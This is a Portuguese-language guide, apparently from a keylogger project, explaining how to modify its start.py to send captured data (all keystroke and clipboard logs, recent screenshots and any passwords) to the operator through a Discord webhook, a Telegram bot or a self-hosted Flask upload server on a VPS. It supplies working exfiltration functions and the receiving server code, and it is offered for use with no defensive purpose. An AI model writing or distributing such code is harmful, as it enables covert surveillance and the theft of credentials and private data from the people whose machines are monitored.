# Alternativas de Envio: Discord e Telegram

Como o Gmail pode bloquear envios frequentes, aqui estão tutoriais passo a passo de como modificar o código para usar Discord ou Telegram.


> **⚠️ ATENÇÃO:** Para usar essas opções, você precisará **modificar o código** do arquivo `start.py`. Recomendo fazer um backup do arquivo original antes de começar.

### O que será enviado?
Esses métodos enviam **exatamente o mesmo arquivo ZIP** que seria enviado por email.
Isso significa que:
1.  **Logs de texto (teclas, clipboard, etc):** Serão enviados **TODOS** que estiverem na pasta.
2.  **Screenshots:** Por padrão, serão enviadas apenas as **10 últimas**.
    *   Se você quiser enviar **TODAS** as screenshots, você precisa alterar a função `create_zip_with_logs` no arquivo `start.py` (removendo o `[:10]`), conforme explicado no arquivo `emails.md`.
3.  **Senhas:** Serão enviadas se houver.

### Limites de Tamanho (Importante!)
Assim como o Gmail, essas plataformas também têm limites de tamanho de arquivo:

*   **Discord Webhook:** Limite de **25MB** por arquivo.
    *   *Igual ao Gmail.* Se passar disso, o envio falha.
*   **Telegram Bot:** Limite de **50MB** por arquivo.
    *   *O dobro do Gmail/Discord.* É a melhor opção se você quiser enviar muitos screenshots ou usar intervalos de tempo maiores.

---

## Opção 1: Discord Webhook (Mais Fácil)

O Discord é excelente porque aceita arquivos grandes e não bloqueia facilmente.

### Passo 1: Criar o Webhook
1.  Crie um servidor no Discord (ou use um existente).
2.  Crie um canal de texto privado (ex: `#logs`).
3.  Vá nas configurações do canal (engrenagem) -> **Integrações** -> **Webhooks**.
4.  Clique em **Novo Webhook**.
5.  Copie a **URL do Webhook**.

### Passo 2: Instalar biblioteca necessária
Você precisará instalar a biblioteca `requests`. Abra o terminal e digite:
```bash
pip install requests
```

### Passo 3: Modificar o código (`start.py`)
1.  Abra o `start.py`.
2.  No início do arquivo, adicione: `import requests`
3.  Adicione a configuração do Webhook logo abaixo das configurações de email:
    ```python
    # CONFIGURAÇÃO DO DISCORD
    DISCORD_WEBHOOK_URL = "COLE_SUA_URL_DO_WEBHOOK_AQUI"
    ```
4.  Substitua a função `send_email_with_attachment` por esta nova função:

```python
def send_to_discord(zip_path):
    """Envia o arquivo ZIP para o Discord via Webhook"""
    try:
        if not os.path.exists(zip_path):
            return False
            
        current_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        # Dados da mensagem
        data = {
            "content": f"📊 **Relatório Keylogger**\n📅 Data: {current_time}\n💻 Computador: {os.getenv('COMPUTERNAME')}"
        }
        
        # Arquivo para envio
        with open(zip_path, 'rb') as f:
            files = {
                'file': (os.path.basename(zip_path), f, 'application/zip')
            }
            response = requests.post(DISCORD_WEBHOOK_URL, data=data, files=files)
            
        if response.status_code in [200, 204]:
            if mode == "debug":
                print("✅ Enviado para o Discord com sucesso!")
            return True
        else:
            if mode == "debug":
                print(f"❌ Erro Discord: {response.status_code} - {response.text}")
            return False
            
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro ao enviar para Discord: {e}")
        return False
```

5.  Por fim, na função `email_worker`, troque a linha que chama `send_email_with_attachment(...)` por:
    ```python
    success = send_to_discord(zip_path)
    ```

---

## Opção 2: Telegram Bot

O Telegram também é muito seguro e prático.

### Passo 1: Criar o Bot
1.  No Telegram, procure por **@BotFather**.
2.  Envie o comando `/newbot`.
3.  Dê um nome e um username para o bot.
4.  Ele vai te dar um **TOKEN**. Guarde-o.
5.  Inicie uma conversa com seu novo bot (clique em Start).
6.  Para pegar seu **CHAT ID**, procure por **@userinfobot** e clique em Start. Ele vai te dar seu ID numérico.

### Passo 2: Instalar biblioteca
```bash
pip install requests
```

### Passo 3: Modificar o código (`start.py`)
1.  Importe o requests no início: `import requests`
2.  Adicione as configurações:
    ```python
    # CONFIGURAÇÃO DO TELEGRAM
    TELEGRAM_TOKEN = "SEU_TOKEN_AQUI"
    TELEGRAM_CHAT_ID = "SEU_CHAT_ID_AQUI"
    ```
3.  Adicione esta função no lugar da função de email:

```python
def send_to_telegram(zip_path):
    """Envia o arquivo ZIP para o Telegram"""
    try:
        if not os.path.exists(zip_path):
            return False
            
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendDocument"
        current_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        caption = f"Relatório Keylogger - {current_time}"
        
        with open(zip_path, 'rb') as f:
            files = {'document': f}
            data = {'chat_id': TELEGRAM_CHAT_ID, 'caption': caption}
            response = requests.post(url, data=data, files=files)
            
        if response.status_code == 200:
            if mode == "debug":
                print("✅ Enviado para o Telegram com sucesso!")
            return True
        else:
            if mode == "debug":
                print(f"❌ Erro Telegram: {response.text}")
            return False
            
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro ao enviar para Telegram: {e}")
        return False
```


4.  Na função `email_worker`, chame `send_to_telegram(zip_path)` ao invés de enviar email.

---

## Opção 3: VPS / Servidor Próprio (A Melhor Opção)

Se você tem uma VPS Linux, essa é a **melhor solução de todas**.
*   **Sem limites de tamanho:** Você pode enviar arquivos de 1GB se quiser.
*   **Sem bloqueios:** O servidor é seu, ninguém vai te banir.
*   **Totalmente privado.**

### Passo 1: Preparar a VPS (O Servidor)
Na sua VPS, você precisa rodar um pequeno script para receber os arquivos.
1.  Crie um arquivo chamado `server.py` na VPS:
    ```python
    from flask import Flask, request
    import os

    app = Flask(__name__)
    UPLOAD_FOLDER = 'uploads'

    if not os.path.exists(UPLOAD_FOLDER):
        os.makedirs(UPLOAD_FOLDER)

    @app.route('/upload', methods=['POST'])
    def upload_file():
        if 'file' not in request.files:
            return 'No file part', 400
        file = request.files['file']
        if file.filename == '':
            return 'No selected file', 400
        if file:
            filename = file.filename
            file.save(os.path.join(UPLOAD_FOLDER, filename))
            return 'File uploaded successfully', 200

    if __name__ == '__main__':
        # Roda na porta 5000
        app.run(host='0.0.0.0', port=5000)
    ```
2.  Instale o Flask: `pip install flask`
3.  Rode o servidor: `python3 server.py`
    *   *Nota: Para produção, use gunicorn ou screen para manter rodando.*

### Passo 2: Modificar o código (`start.py`)
1.  Importe o requests: `import requests`
2.  Adicione a URL da sua VPS:
    ```python
    # CONFIGURAÇÃO DA VPS
    VPS_UPLOAD_URL = "http://SEU_IP_DA_VPS:5000/upload"
    ```
3.  Adicione a função de envio:

```python
def send_to_vps(zip_path):
    """Envia o arquivo ZIP para sua VPS"""
    try:
        if not os.path.exists(zip_path):
            return False
            
        with open(zip_path, 'rb') as f:
            files = {'file': f}
            response = requests.post(VPS_UPLOAD_URL, files=files)
            
        if response.status_code == 200:
            if mode == "debug":
                print("✅ Enviado para VPS com sucesso!")
            return True
        else:
            if mode == "debug":
                print(f"❌ Erro VPS: {response.status_code} - {response.text}")
            return False
            
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro ao enviar para VPS: {e}")
        return False
```

4.  Na função `email_worker`, chame `send_to_vps(zip_path)`.
